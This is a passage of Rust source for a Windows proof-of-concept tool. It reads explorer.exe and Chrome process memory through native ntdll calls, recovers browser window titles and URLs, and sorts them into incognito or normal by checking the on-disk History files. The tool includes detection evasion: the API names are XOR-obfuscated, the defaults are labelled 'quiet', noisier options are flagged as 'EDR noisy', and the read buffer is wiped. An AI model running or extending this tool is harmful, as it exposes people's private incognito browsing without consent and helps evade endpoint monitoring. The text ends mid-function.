// chrome-incognito-residue: Rust implementation

#![cfg(windows)]

use std::collections::{HashMap, HashSet};
use std::env;
use std::ffi::c_void;
use std::mem::size_of;
use std::path::{Path, PathBuf};
use std::process::ExitCode;
use std::time::Instant;

use windows::core::{Error, PCSTR};
use windows::Wdk::Foundation::OBJECT_ATTRIBUTES;
use windows::Win32::Foundation::{
    CloseHandle, FARPROC, HANDLE, HMODULE, NTSTATUS, OBJECT_ATTRIBUTE_FLAGS,
};
use windows::Win32::System::Console::SetConsoleOutputCP;
use windows::Win32::System::Diagnostics::ToolHelp::{
    CreateToolhelp32Snapshot, Process32FirstW, Process32NextW, PROCESSENTRY32W, TH32CS_SNAPPROCESS,
};
use windows::Win32::System::LibraryLoader::{GetModuleHandleW, GetProcAddress};
use windows::Win32::System::Memory::{
    MEMORY_BASIC_INFORMATION, MEM_COMMIT, MEM_IMAGE, MEM_PRIVATE, PAGE_GUARD, PAGE_NOACCESS,
    PAGE_READWRITE,
};
use windows::Win32::System::WindowsProgramming::CLIENT_ID;

const CHUNK: usize = 16 * 1024 * 1024;
const OVERLAP: usize = 4096;
const MAX_ASCII_TITLE: usize = 300;
const MAX_WIDE_TITLE_BYTES: usize = 600;
const MAX_USER_ADDR: usize = 0x7FFF_FFFF_0000;
const URL_MAX_CHARS: usize = 2048;
const URL_MIN_LEN: usize = 12;
const URL_MIN_COPIES: u32 = 3;

/// PAGE_READONLY | PAGE_READWRITE | PAGE_WRITECOPY | PAGE_EXECUTE_READ |
/// PAGE_EXECUTE_READWRITE | PAGE_EXECUTE_WRITECOPY

const READABLE_MASK: u32 = 0x02 | 0x04 | 0x08 | 0x20 | 0x40 | 0x80;
const MAX_DISK_FILE: u64 = 200 * 1024 * 1024;
const MIN_TITLE_CORE: usize = 6;
const MAX_TITLE_CORE_CHARS: usize = 60;

/// PROCESS_QUERY_INFORMATION | PROCESS_VM_READ (MSDN: process security and
/// access rights). Minimum rights for NtQueryVirtualMemory(MemoryBasicInformation)
/// and NtReadVirtualMemory. No write/operation/thread rights are requested.
const PROCESS_ACCESS: u32 = 0x0400 | 0x0010;

/// Chrome top level window title suffix. Add other Chromium browsers here.
const SUFFIX: &str = " - Google Chrome";

/// ntdll export names, XOR 0x5A so the plaintext strings are not in the binary.
const XOR_KEY: u8 = 0x5A;

const NT_OPEN_PROCESS: &[u8] = &[
    0x14, 0x2E, 0x15, 0x2A, 0x3F, 0x34, 0x0A, 0x28, 0x35, 0x39, 0x3F, 0x29, 0x29,
];

const NT_QUERY_VIRTUAL_MEMORY: &[u8] = &[
    0x14, 0x2E, 0x0B, 0x2F, 0x3F, 0x28, 0x23, 0x0C, 0x33, 0x28, 0x2E, 0x2F, 0x3B, 0x36, 0x17, 0x3F,
    0x37, 0x35, 0x28, 0x23,
];

const NT_READ_VIRTUAL_MEMORY: &[u8] = &[
    0x14, 0x2E, 0x08, 0x3F, 0x3B, 0x3E, 0x0C, 0x33, 0x28, 0x2E, 0x2F, 0x3B, 0x36, 0x17, 0x3F, 0x37,
    0x35, 0x28, 0x23,
];

const CHROME_PAGES: &[&str] = &[
    "what's new",
    "new tab",
    "new incognito tab",
    "untitled",
    "settings",
    "downloads",
    "history",
    "extensions",
    "bookmarks",
    "password manager",
    "welcome to chrome",
    "chrome web store",
    "google chrome",
    "sign in - google accounts",
    "privacy guide",
    "privacy and security",
    "delete browsing data",
    "clear browsing data",
    "third-party cookies",
    "site settings",
    "security",
    "autofill and passwords",
    "payment methods",
    "search engine",
    "appearance",
    "on startup",
    "performance",
    "system",
    "reset settings",
    "about chrome",
    "profiles",
    "ai innovations",
];

const URL_NOISE: &[&str] = &[
    "chrome://",
    "chrome-extension://",
    "chrome-search://",
    "devtools://",
    "ogads-pa.",
    "/about/products?tab=",
    "utm_source=chrome",
    "myactivity.google.com/",
    "chrome.google.com/data",
    "wallet.google.com/",
    "policies.google.com/",
    "gemini.google.com/apps",
    "support.google.com/a/answer/15706919",
    "ga-chrome-actions",
    "source=chrome.crn",
    "typography",
    "monotype.com",
    "agfamonotype",
    "scripts.sil.org",
    "unicode.org/copyright",
    "wiki/mit_license",
    "fontbureau.com",
    "itcfonts.com",
    "founder.com.cn",
    "fonts.google.com",
    "/blob/main/license",
    "/blob/master/license",
    "adobe.com/type",
    "linotype.com",
    "fontfabric",
    "ascenderfonts",
    "bitstream.com",
    "urwpp.de",
    "update.googleapis.com",
    "clients1.google",
    "clients2.google",
    "clients3.google",
    "clients4.google",
    "clientservices.googleapis",
    "safebrowsing",
    "gstatic.com",
    "www.w3.org",
    "schemas.microsoft.com",
    "schemas.openxmlformats",
    "://localhost",
    "://127.0.0.1",
    "purl.org",
    "ns.adobe.com",
    "schema.org",
    "googleapis.com/",
    "gvt1.com",
    "chromium.org",
    "goo.gl/",
    "crbug.com",
    "content-autofill",
    "optimizationguide",
    "accounts.google.com/",
    "csp.withgoogle.com",
    "ogs.google.com",
    "play.google.com/log",
    "doubleclick.net",
    "google-analytics.com",
    "googletagmanager",
    "googlesyndication",
    "adtrafficquality",
    "sentry.io",
    "datadoghq",
    "cloudflareinsights",
    "/gen_204",
    "/log_event",
    "/error/",
    "browser_reporting",
    "cspreport",
    "/beacon",
    "support.google.com/chrome",
    "chromeenterprise.google",
    "chromestatus.com",
    "google.com/chrome/",
    "unisolated.invalid",
    "dns-tunnel-check",
    "privacy-gateway",
    "pki.goog",
    "digicert.com",
    "verisign.com",
    "/pkiops/",
    "/pki/",
    "crl.",
    "ocsp.",
    "aka.ms/",
    "go.microsoft.com/fwlink",
    "usp=chrome_",
    "chrome_newtab",
    "/installwebapp",
    "dl.google.com",
    "google.com/dl/",
    "delivery.mp.microsoft.com",
    "edgedl.me.gvt1",
    "www.bing.com/chrome/",
    "ecosia.org/newtab",
];

const URL_RESOURCE_EXTS: &[&str] = &[
    "ico",
    "png",
    "jpg",
    "jpeg",
    "gif",
    "svg",
    "webp",
    "avif",
    "css",
    "js",
    "mjs",
    "woff",
    "woff2",
    "ttf",
    "otf",
    "map",
    "json",
    "wasm",
    "webmanifest",
    "crt",
    "crl",
];

type NtOpenProcessFn = unsafe extern "system" fn(
    *mut HANDLE,
    u32,
    *const OBJECT_ATTRIBUTES,
    *const CLIENT_ID,
) -> NTSTATUS;

/// MemoryInformationClass: 0 = MemoryBasicInformation (phnt ntmmapi.h).
type NtQueryVirtualMemoryFn = unsafe extern "system" fn(
    HANDLE,
    *const c_void,
    i32,
    *mut c_void,
    usize,
    *mut usize,
) -> NTSTATUS;

type NtReadVirtualMemoryFn =
    unsafe extern "system" fn(HANDLE, *const c_void, *mut c_void, usize, *mut usize) -> NTSTATUS;

struct NativeApi {
    open_process: NtOpenProcessFn,
    query_virtual_memory: NtQueryVirtualMemoryFn,
    read_virtual_memory: NtReadVirtualMemoryFn,
}

fn decode_export_name(obf: &[u8]) -> Vec<u8> {
    let mut v: Vec<u8> = obf.iter().map(|b| b ^ XOR_KEY).collect();
    v.push(0);
    v
}

unsafe fn resolve_export<T: Copy>(module: HMODULE, name: &[u8]) -> Result<T, String> {
    let proc: FARPROC = GetProcAddress(module, PCSTR(name.as_ptr()));
    match proc {
        Some(_) => Ok(std::mem::transmute_copy::<FARPROC, T>(&proc)),
        None => Err(format!(
            "ntdll export not found: {}",
            String::from_utf8_lossy(&name[..name.len().saturating_sub(1)])
        )),
    }
}

impl NativeApi {
    fn load() -> Result<Self, String> {
        unsafe {
            let module = GetModuleHandleW(windows::core::w!("ntdll.dll"))
                .map_err(|e| format!("GetModuleHandleW(ntdll.dll): {e}"))?;
            let open_name = decode_export_name(NT_OPEN_PROCESS);
            let query_name = decode_export_name(NT_QUERY_VIRTUAL_MEMORY);
            let read_name = decode_export_name(NT_READ_VIRTUAL_MEMORY);
            Ok(NativeApi {
                open_process: resolve_export(module, &open_name)?,
                query_virtual_memory: resolve_export(module, &query_name)?,
                read_virtual_memory: resolve_export(module, &read_name)?,
            })
        }
    }

    fn open_process(&self, pid: u32) -> Result<HANDLE, String> {
        let oa = OBJECT_ATTRIBUTES {
            Length: size_of::<OBJECT_ATTRIBUTES>() as u32,
            RootDirectory: HANDLE::default(),
            ObjectName: std::ptr::null(),
            Attributes: OBJECT_ATTRIBUTE_FLAGS(0),
            SecurityDescriptor: std::ptr::null(),
            SecurityQualityOfService: std::ptr::null(),
        };

        let cid = CLIENT_ID {
            UniqueProcess: HANDLE(pid as usize as *mut c_void),
            UniqueThread: HANDLE::default(),
        };

        let mut handle = HANDLE::default();

        let status = unsafe { (self.open_process)(&mut handle, PROCESS_ACCESS, &oa, &cid) };

        if status.0 < 0 {
            Err(ntstatus_str(status))
        } else {
            Ok(handle)
        }
    }
}

fn ntstatus_str(status: NTSTATUS) -> String {
    let code = status.0 as u32;
    let name = match code {
        0xC0000022 => Some("STATUS_ACCESS_DENIED"),
        0xC000000D => Some("STATUS_INVALID_PARAMETER"),
        0xC0000008 => Some("STATUS_INVALID_HANDLE"),
        0xC0000005 => Some("STATUS_ACCESS_VIOLATION"),
        0x8000000D => Some("STATUS_PARTIAL_COPY"),
        _ => None,
    };
    match name {
        Some(n) => format!("{n} (0x{code:08X})"),
        None => format!("NTSTATUS 0x{code:08X}"),
    }
}

#[derive(Clone, Copy, PartialEq, Eq)]
enum Class {
    Incognito,
    Normal,
    Unclassified,
}

impl Class {
    fn label(self) -> &'static str {
        match self {
            Class::Incognito => "incognito",
            Class::Normal => "normal",
            Class::Unclassified => "unclassified",
        }
    }
    fn rank(self) -> u8 {
        match self {
            Class::Incognito => 0,
            Class::Unclassified => 1,
            Class::Normal => 2,
        }
    }
}

#[derive(Clone)]
struct TitleStat {
    title: String,
    class: Class,
    utf16le: u32,
    ascii: u32,
    first_addr: u64,
    first_protect: u32,
    first_type: u32,
}

#[derive(Clone)]
struct UrlStat {
    url: String,
    class: Class,
    utf16le: u32,
    ascii: u32,
    first_addr: u64,
    first_protect: u32,
    first_type: u32,
}

struct ProcessReport {
    process: String,
    pid: u32,
    ok: bool,
    error: Option<String>,
    bytes_read: u64,
    regions_read: u32,
    queries: u64,
    reads: u64,
    elapsed_ms: u128,
    profile: Option<String>,
    disk_files: usize,
    disk_bytes: u64,
    titles: Vec<TitleStat>,
    urls: Vec<UrlStat>,
}

struct Target {
    pid: u32,
    name: String,
    want_titles: bool,
    want_urls: bool,
}

struct Args {
    pid: Option<u32>,
    json: bool,
    help: bool,
    user_data_dir: Option<PathBuf>,
    no_disk_check: bool,
    disk_all_files: bool,
    all_regions: bool,
}

impl Args {
    fn parse() -> Result<Self, String> {
        let mut a = Args {
            pid: None,
            json: false,
            help: false,
            user_data_dir: None,
            no_disk_check: false,
            disk_all_files: false,
            all_regions: false,
        };

        let mut it = env::args().skip(1);

        while let Some(arg) = it.next() {
            match arg.as_str() {
                "--pid" => {
                    let v = it.next().ok_or("--pid needs a value")?;
                    let pid: u32 = v.parse().map_err(|_| format!("invalid pid: {v}"))?;
                    a.pid = Some(pid);
                }
                "--json" => a.json = true,
                "--help" | "-h" => a.help = true,
                "--user-data-dir" => {
                    let v = it.next().ok_or("--user-data-dir needs a value")?;
                    a.user_data_dir = Some(PathBuf::from(v));
                }
                "--no-disk-check" => a.no_disk_check = true,
                "--disk-all-files" => a.disk_all_files = true,
                "--all-regions" => a.all_regions = true,
                other => return Err(format!("unknown argument: {other}")),
            }
        }
        Ok(a)
    }
}

fn usage() {
    println!(
        "poc-explorer (Rust): Chrome window title residue in process memory\n\
         \n\
         USAGE:\n\
         \x20 poc-explorer.exe                  explorer.exe titles + running Chrome URLs\n\
         \x20 poc-explorer.exe --pid <pid>      scan one process\n\
         \x20 poc-explorer.exe --user-data-dir <path>  Chrome User Data root (or profile dir)\n\
         \x20 poc-explorer.exe --no-disk-check  skip incognito/normal classification\n\
         \x20 poc-explorer.exe --json           JSON output\n\
         \n\
         OPSEC defaults (quiet):\n\
         \x20 native ntdll memory calls resolved at runtime by obfuscated name\n\
         \x20 (kernel32 process and memory scan helper imports are not used)\n\
         \x20 scan: MEM_PRIVATE + PAGE_READWRITE regions only, 16 MB read chunks\n\
         \x20 disk check: History database files only (never Cookies/Login Data)\n\
         \x20 read buffer zeroed before release\n\
         \n\
         LOUD options:\n\
         \x20 --all-regions      also scan committed readable non image regions (MAPPED/R, ...)\n\
         \x20 --disk-all-files   classify against every file in the profile dirs\n\
         \x20                    (touches Cookies / Login Data / Web Data; EDR noisy)"
    );
}

fn main() -> ExitCode {
    unsafe {
        let _ = SetConsoleOutputCP(65001);
    }
    let args = match Args::parse() {
        Ok(a) => a,
        Err(msg) => {
            eprintln!("error: {msg}\n");
            usage();
            return ExitCode::from(2);
        }
    };
    if args.help {
        usage();
        return ExitCode::SUCCESS;
    }

    let nt = match NativeApi::load() {
        Ok(n) => n,
        Err(e) => {
            eprintln!("error: {e}");
            return ExitCode::from(1);
        }
    };

    let procs = match list_processes() {
        Ok(p) => p,
        Err(e) => {
            eprintln!("error: process snapshot failed: {e}");
            return ExitCode::from(1);
        }
    };

    let targets: Vec<Target> = if let Some(pid) = args.pid {
        let name = procs
            .iter()
            .find(|(p, _, _)| *p == pid)
            .map(|(_, _, n)| n.clone())
            .unwrap_or_else(|| "unknown".into());
        let want_urls = name.eq_ignore_ascii_case("chrome.exe");
        vec![Target {
            pid,
            name,
            want_titles: true,
            want_urls,
        }]
    } else {
        let mut t: Vec<Target> = procs
            .iter()
            .filter(|(_, _, n)| n.eq_ignore_ascii_case("explorer.exe"))
            .map(|(pid, _, name)| Target {
                pid: *pid,
                name: name.clone(),
                want_titles: true,
                want_urls: false,
            })
            .collect();
        if t.is_empty() {
            eprintln!("error: no explorer.exe process found (use --pid <pid>)");
            return ExitCode::from(1);
        }
        let chrome_pids: HashSet<u32> = procs
            .iter()
            .filter(|(_, _, n)| n.eq_ignore_ascii_case("chrome.exe"))
            .map(|(p, _, _)| *p)
            .collect();
        let mains: Vec<Target> = procs
            .iter()
            .filter(|(_, ppid, n)| {
                n.eq_ignore_ascii_case("chrome.exe") && !chrome_pids.contains(ppid)
            })
            .map(|(pid, _, _)| Target {
                pid: *pid,
                name: "chrome.exe".into(),
                want_titles: false,
                want_urls: true,
            })
            .collect();
        t.extend(mains);
        t
    };
    let mut reports: Vec<ProcessReport> = targets
        .into_iter()
        .map(|t| {
            scan_pid(
                t.pid,
                &t.name,
                &nt,
                args.all_regions,
                t.want_titles,
                t.want_urls,
            )
        })
        .collect();

    let mut unique_titles: Vec<String> = Vec::new();
    let mut unique_urls: Vec<String> = Vec::new();
    {
        let mut seen_titles: HashSet<String> = HashSet::new();
        let mut seen_urls: HashSet<String> = HashSet::new();
        for r in &reports {
            for t in &r.titles {
                if seen_titles.insert(t.title.clone()) {
                    unique_titles.push(t.title.clone());
                }
            }
            for u in &r.urls {
                if seen_urls.insert(u.url.clone()) {
                    unique_urls.push(u.url.clone());
                }
            }
        }
    }

    let mut queries: Vec<(String, Vec<u8>, Vec<u8>)> = Vec::new();
    for t in &unique_titles {
        if let Some((ascii, wide)) = title_core(t) {
            queries.push((t.clone(), ascii, wide));
        }
    }
    for u in &unique_urls {
        if let Some((ascii, wide)) = url_core(u) {
            queries.push((u.clone(), ascii, wide));
        }
    }

    let mut class_by_key: HashMap<String, Class> = HashMap::new();
    let mut profile_display: Option<String> = None;
    let mut disk_files = 0usize;
    let mut disk_bytes = 0u64;

    if !args.no_disk_check {
        let root = args.user_data_dir.clone().or_else(default_user_data_dir);
        match root {
            Some(root) => match DiskIndex::build(&root, &queries, args.disk_all_files) {
                Ok(idx) => {
                    profile_display = Some(root.display().to_string());
                    disk_files = idx.files;
                    disk_bytes = idx.bytes;
                    for key in unique_titles.iter().chain(unique_urls.iter()) {
                        let c = if idx.matched.contains(key) {
                            Class::Normal
                        } else {
                            Class::Incognito
                        };
                        class_by_key.insert(key.clone(), c);
                    }
                }
                Err(msg) => {
                    eprintln!("warning: {msg}; classification skipped");
                }
            },
            None => eprintln!("warning: LOCALAPPDATA is not set; classification skipped"),
        }
    }

    for r in &mut reports {
        r.profile = profile_display.clone();
        r.disk_files = disk_files;
        r.disk_bytes = disk_bytes;
        for t in &mut r.titles {
            t.class = class_by_key
                .get(&t.title)
                .copied()
                .unwrap_or(Class::Unclassified);
        }
        r.titles.sort_by(|a, b| {
            a.class
                .rank()
                .cmp(&b.class.rank())
                .then_with(|| (b.utf16le + b.ascii).cmp(&(a.utf16le + a.ascii)))
                .then_with(|| a.title.cmp(&b.title))
        });
        for u in &mut r.urls {
            u.class = class_by_key
                .get(&u.url)
                .copied()
                .unwrap_or(Class::Unclassified);
        }
        r.urls.sort_by(|a, b| {
            a.class
                .rank()
                .cmp(&b.class.rank())
                .then_with(|| (b.utf16le + b.ascii).cmp(&(a.utf16le + a.ascii)))
                .then_with(|| a.url.cmp(&b.url))
        });
    }

    let scanned = reports.iter().filter(|r| r.ok).count();

    if args.json {
        let out: Vec<&ProcessReport> = reports.iter().collect();
        println!("{}", reports_to_json(&out));
    } else {
        print_reports(&reports);
    }

    if scanned == 0 {
        ExitCode::from(1)
    } else {
        ExitCode::SUCCESS
    }
}

fn list_processes() -> Result<Vec<(u32, u32, String)>, Error> {
    unsafe {
        let snap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0)?;
        let mut out = Vec::new();
        let mut pe = PROCESSENTRY32W {
            dwSize: size_of::<PROCESSENTRY32W>() as u32,
            ..Default::default()
        };
        if Process32FirstW(snap, &mut pe).is_ok() {
            loop {
                let len = pe
                    .szExeFile
                    .iter()
                    .position(|&c| c == 0)
                    .unwrap_or(pe.szExeFile.len());
                let name = String::from_utf16_lossy(&pe.szExeFile[..len]);
                out.push((pe.th32ProcessID, pe.th32ParentProcessID, name));
                if Process32NextW(snap, &mut pe).is_err() {
                    break;
                }
            }
        }
        let _ = CloseHandle(snap);
        Ok(out)
    }
}

fn scan_pid(
    pid: u32,
    process: &str,
    nt: &NativeApi,
    all_regions: bool,
    want_titles: bool,
    want_urls: bool,
) -> ProcessReport {
    let started = Instant::now();
    let mut rep = ProcessReport {
        process: process.to_string(),
        pid,
        ok: false,
        error: None,
        bytes_read: 0,
        regions_read: 0,
        queries: 0,
        reads: 0,
        elapsed_ms: 0,
        profile: None,
        disk_files: 0,
        disk_bytes: 0,
        titles: Vec::new(),
        urls: Vec::new(),
    };

    let handle = match nt.open_process(pid) {
        Ok(h) => h,
        Err(e) => {
            rep.error = Some(e);
            rep.elapsed_ms = started.elapsed().as_millis();
            return rep;
        }
    };
    rep.ok = true;

    let suffix_ascii = SUFFIX.as_bytes();
    let suffix_wide: Vec<u8> = SUFFIX
        .encode_utf16()
        .flat_map(|u| u.to_le_bytes())
        .collect();
    let mut titles: Vec<TitleStat> = Vec::new();
    let mut urls: Vec<UrlStat> = Vec::new();
    let mut buf = vec![0u8; CHUNK + OVERLAP];

    let mut addr: usize = 0;
    while addr < MAX_USER_ADDR {
        let mut mbi = MEMORY_BASIC_INFORMATION::default();
        let mut ret_len = 0usize;
        // MemoryInformationClass 0 = MemoryBasicInformation (phnt ntmmapi.h).
        let status = unsafe {
            (nt.query_virtual_memory)(
                handle,
                addr as *const c_void,
                0,
                &mut mbi as *mut MEMORY_BASIC_INFORMATION as *mut c_void,
                size_of::<MEMORY_BASIC_INFORMATION>(),
                &mut ret_len,
            )
        };
        rep.queries += 1;
        if status.0 < 0 {
            break;
        }
        let base = mbi.BaseAddress as usize;
        let size = mbi.RegionSize;
        if size == 0 {
            break;
        }
        let end = match base.checked_add(size) {
            Some(v) => v,
            None => break,
        };
        let p = mbi.Protect.0;
        let broad = all_regions || want_urls;
        let selected = if broad {
            // Broad rule: committed, readable, non image, no guard/noaccess.
            mbi.State == MEM_COMMIT
                && mbi.Type != MEM_IMAGE
                && (p & READABLE_MASK) != 0
                && (p & (PAGE_GUARD.0 | PAGE_NOACCESS.0)) == 0
        } else {
            // Quiet default: only private read/write heap pages (modifier bits ignored).
            mbi.State == MEM_COMMIT
                && mbi.Type == MEM_PRIVATE
                && (p & 0xFF) == PAGE_READWRITE.0
                && (p & (PAGE_GUARD.0 | PAGE_NOACCESS.0)) == 0
        };
        if selected {
            scan_region(
                nt,
                handle,
                base,
                size,
                p,
                mbi.Type.0,
                suffix_ascii,
                &suffix_wide,
                &mut buf,
                want_titles,
                want_urls,
                &mut titles,
                &mut urls,
                &mut rep,
            );
        }
        if end <= addr {
            break;
        }
        addr = end;
    }
    let _ = unsafe { CloseHandle(handle) };

    // Wipe the scan buffer so recovered strings do not linger in our heap pages.
    unsafe {
        std::ptr::write_bytes(buf.as_mut_ptr(), 0, buf.len());
    }
    std::hint::black_box(buf.as_ptr());

    titles.sort_by(|a, b| {
        a.class
            .rank()
            .cmp(&b.class.rank())
            .then_with(|| (b.utf16le + b.ascii).cmp(&(a.utf16le + a.ascii)))
            .then_with(|| a.title.cmp(&b.title))
    });
    urls.retain(|u| u.utf16le + u.ascii >= URL_MIN_COPIES);
    urls.sort_by(|a, b| {
        a.class
            .rank()
            .cmp(&b.class.rank())
            .then_with(|| (b.utf16le + b.ascii).cmp(&(a.utf16le + a.ascii)))
            .then_with(|| a.url.cmp(&b.url))
    });
    rep.titles = titles;
    rep.urls = urls;
    rep.elapsed_ms = started.elapsed().as_millis();
    rep
}

#[allow(clippy::too_many_arguments)]
fn scan_region(
    nt: &NativeApi,
    handle: HANDLE,
    base: usize,
    size: usize,
    protect: u32,
    ty: u32,
    suffix_ascii: &[u8],
    suffix_wide: &[u8],
    buf: &mut [u8],
    want_titles: bool,
    want_urls: bool,
    titles: &mut Vec<TitleStat>,
    urls: &mut Vec<UrlStat>,
    rep: &mut ProcessReport,
) {
    let mut off = 0usize;
    let mut carry = 0usize;
    let mut chunks_ok = 0u32;

    while off < size {
        let n = CHUNK.min(size - off);
        let mut got = 0usize;
        let status = unsafe {
            (nt.read_virtual_memory)(
                handle,
                (base + off) as *const c_void,
                buf[carry..carry + n].as_mut_ptr() as *mut c_void,
                n,
                &mut got,
            )
        };
        rep.reads += 1;
        // STATUS_PARTIAL_COPY (0x8000000D) can still return bytes; trust `got`.
        let _ = status;
        if got == 0 {
            carry = 0;
            off += n;
            continue;
        }
        chunks_ok += 1;
        rep.bytes_read += got as u64;

        let window_len = carry + got;
        let win_abs = (base + off) - carry;
        scan_window(
            &buf[..window_len],
            win_abs,
            carry,
            suffix_ascii,
            suffix_wide,
            protect,
            ty,
            want_titles,
            want_urls,
            titles,
            urls,
        );

        let new_carry = OVERLAP.min(window_len);
        buf.copy_within(window_len - new_carry..window_len, 0);
        carry = new_carry;
        off += n;
    }
    if chunks_ok > 0 {
        rep.regions_read += 1;
    }
}

#[allow(clippy::too_many_arguments)]
fn scan_window(
    win: &[u8],
    win_abs: usize,
    carry: usize,
    suffix_ascii: &[u8],
    suffix_wide: &[u8],
    protect: u32,
    ty: u32,
    want_titles: bool,
    want_urls: bool,
    titles: &mut Vec<TitleStat>,
    urls: &mut Vec<UrlStat>,
) {
    if want_titles {
        let mut i = 0usize;
        let alen = suffix_ascii.len();
        while i + alen <= win.len() {
            let Some(rel) = find_bytes(&win[i..], suffix_ascii) else {
                break;
            };
            let at = i + rel;
            let end = at + alen;
            if end > carry && (end == win.len() || !is_ascii_print(win[end])) {
                let mut j = at;
                while j > 0 && at - j < MAX_ASCII_TITLE && is_ascii_print(win[j - 1]) {
                    j -= 1;
                }
                if let Ok(s) = std::str::from_utf8(&win[j..at]) {
                    if let Some(title) = clean_title(s) {
                        record_title(titles, title, false, (win_abs + j) as u64, protect, ty);
                    }
                }
            }
            i = at + 1;
        }

        let mut i = 0usize;
        let wlen = suffix_wide.len();
        while i + wlen <= win.len() {
            let Some(rel) = find_bytes(&win[i..], suffix_wide) else {
                break;
            };
            let at = i + rel;
            let end = at + wlen;
            if end > carry && ((win_abs + at) & 1) == 0 {
                // Printable ASCII only; non ASCII code units would glue adjacent
                // heap garbage onto the title.
                let mut j = at;
                while j >= 2 && at - j < MAX_WIDE_TITLE_BYTES {
                    let cu = u16::from_le_bytes([win[j - 2], win[j - 1]]);
                    if !(0x20..0x7F).contains(&cu) {
                        break;
                    }
                    j -= 2;
                }
                if at > j {
                    let units: Vec<u16> = win[j..at]
                        .chunks_exact(2)
                        .map(|c| u16::from_le_bytes([c[0], c[1]]))
                        .collect();
                    let decoded = String::from_utf16_lossy(&units);
                    if let Some(title) = clean_title(&decoded) {
                        record_title(titles, title, true, (win_abs + j) as u64, protect, ty);
                    }
                }
            }
            i = at + 1;
        }
    }

    if want_urls {
        scan_urls_window(win, win_abs, carry, protect, ty, urls);
    }
}

fn is_url_char(b: u8) -> bool {
    b.is_ascii_alphanumeric()
        || matches!(
            b,
            b'-' | b'.'
                | b'_'
                | b'~'
                | b':'
                | b'/'
                | b'?'
                | b'#'
                | b'['
                | b']'
                | b'@'
                | b'!'
                | b'$'
                | b'&'
                | b'\''
                | b'('
                | b')'
                | b'*'
                | b'+'
                | b','
                | b';'
                | b'='
                | b'%'
        )
}

const URL_SCHEMES: [&[u8]; 2] = [b"http://", b"https://"];

fn scan_urls_window(
    win: &[u8],
    win_abs: usize,
    carry: usize,
    protect: u32,
    ty: u32,
    urls: &mut Vec<UrlStat>,
) {
    for needle in URL_SCHEMES {
        let mut i = 0usize;
        while i + needle.len() <= win.len() {
            let Some(rel) = find_bytes(&win[i..], needle) else {
                break;
            };
            let at = i + rel;
            let mut end = at + needle.len();
            while end < win.len() && end - at < URL_MAX_CHARS && is_url_char(win[end]) {
                end += 1;
            }
            if end > carry && end < win.len() && end - at >= URL_MIN_LEN {
                if let Ok(s) = std::str::from_utf8(&win[at..end]) {
                    if let Some(url) = clean_url(s) {
                        record_url(urls, url, false, (win_abs + at) as u64, protect, ty);
                    }
                }
            }
            i = at + 1;
        }
    }

    let wide_http: Vec<u8> = "http://"
        .encode_utf16()
        .flat_map(|u| u.to_le_bytes())
        .collect();
    let wide_https: Vec<u8> = "https://"
        .encode_utf16()
        .flat_map(|u| u.to_le_bytes())
        .collect();
    for needle in [&wide_http[..], &wide_https[..]] {
        let mut i = 0usize;
        while i + needle.len() <= win.len() {
            let Some(rel) = find_bytes(&win[i..], needle) else {
                break;
            };
            let at = i + rel;
            if ((win_abs + at) & 1) != 0 {
                i = at + 1;
                continue;
            }
            let mut pos = at + needle.len();
            let mut chars = 0usize;
            while pos + 1 < win.len() && chars < URL_MAX_CHARS {
                let lo = win[pos];
                let hi = win[pos + 1];
                if hi != 0 || !is_url_char(lo) {
                    break;
                }
                pos += 2;
                chars += 1;
            }
            if pos > carry && pos < win.len() && (needle.len() / 2) + chars >= URL_MIN_LEN {
                let mut s = String::with_capacity((pos - at) / 2);
                for k in (at..pos).step_by(2) {
                    s.push(win[k] as char);
                }
                if let Some(url) = clean_url(&s) {
                    record_url(urls, url, true, (win_abs + at) as u64, protect, ty);
                }
            }
            i = at + 1;
        }
    }
}

fn record_title(
    titles: &mut Vec<TitleStat>,
    title: String,
    wide: bool,
    addr: u64,
    protect: u32,
    ty: u32,
) {
    if let Some(t) = titles.iter_mut().find(|t| t.title == title) {
        if wide {
            t.utf16le += 1;
        } else {
            t.ascii += 1;
        }
    } else {
        titles.push(TitleStat {
            title,
            class: Class::Unclassified,
            utf16le: u32::from(wide),
            ascii: u32::from(!wide),
            first_addr: addr,
            first_protect: protect,
            first_type: ty,
        });
    }
}

fn record_url(urls: &mut Vec<UrlStat>, url: String, wide: bool, addr: u64, protect: u32, ty: u32) {
    if let Some(u) = urls.iter_mut().find(|u| u.url == url) {
        if wide {
            u.utf16le += 1;
        } else {
            u.ascii += 1;
        }
    } else {
        urls.push(UrlStat {
            url,
            class: Class::Unclassified,
            utf16le: u32::from(wide),
            ascii: u32::from(!wide),
            first_addr: addr,
            first_protect: protect,
            first_type: ty,
        });
    }
}

fn valid_tld(tld: &str) -> bool {
    let b = tld.as_bytes();
    if (2..=24).contains(&b.len()) && b.iter().all(|c| c.is_ascii_lowercase()) {
        return true;
    }
    if let Some(rest) = tld.strip_prefix("xn--") {
        let rb = rest.as_bytes();
        return (1..=59).contains(&rb.len())
            && rb
                .iter()
                .all(|&c| c.is_ascii_lowercase() || c.is_ascii_digit() || c == b'-');
    }
    false
}

fn has_nonempty_q(low: &str) -> bool {
    let mut s = low;
    while let Some(pos) = s.find("q=") {
        let before = if pos == 0 {
            None
        } else {
            s.as_bytes().get(pos - 1).copied()
        };
        let after = s.as_bytes().get(pos + 2).copied();
        if matches!(before, Some(b'?') | Some(b'&'))
            && matches!(after, Some(c) if c != b'&' && c != b'#')
        {
            return true;
        }
        s = &s[pos + 2..];
    }
    false
}

fn has_glued_url(low: &str) -> bool {
    if low.len() <= 8 {
        return false;
    }
    let tail = &low[8..];
    for pat in ["http://", "https://"] {
        let mut start = 0usize;
        while let Some(p) = tail[start..].find(pat) {
            let idx = start + p;
            if idx > 0 {
                let prev = tail.as_bytes()[idx - 1];
                if prev.is_ascii_lowercase() || prev.is_ascii_digit() {
                    return true;
                }
            }
            start = idx + pat.len();
        }
    }
    false
}

fn is_resource_path(plow: &str) -> bool {
    for ext in URL_RESOURCE_EXTS {
        let dot = format!(".{ext}");
        if plow.ends_with(&dot) {
            return true;
        }
        if plow.len() > dot.len() {
            let last = plow.as_bytes()[plow.len() - 1];
            if last.is_ascii_alphanumeric() && plow[..plow.len() - 1].ends_with(&dot) {
                return true;
            }
        }
    }
    false
}

fn clean_url(raw: &str) -> Option<String> {
    let mut u: String = raw
        .trim_end_matches(['.', ',', ';', ':', '\'', '"', ')', ']', '}', '>'])
        .to_string();
    let start = u.len().min(8);
    let tail = &u[start..];
    if let Some(p) = tail.find("/http://").or_else(|| tail.find("/https://")) {
        u = u[start + p + 1..].to_string();
    }
    let low = u.to_ascii_lowercase();
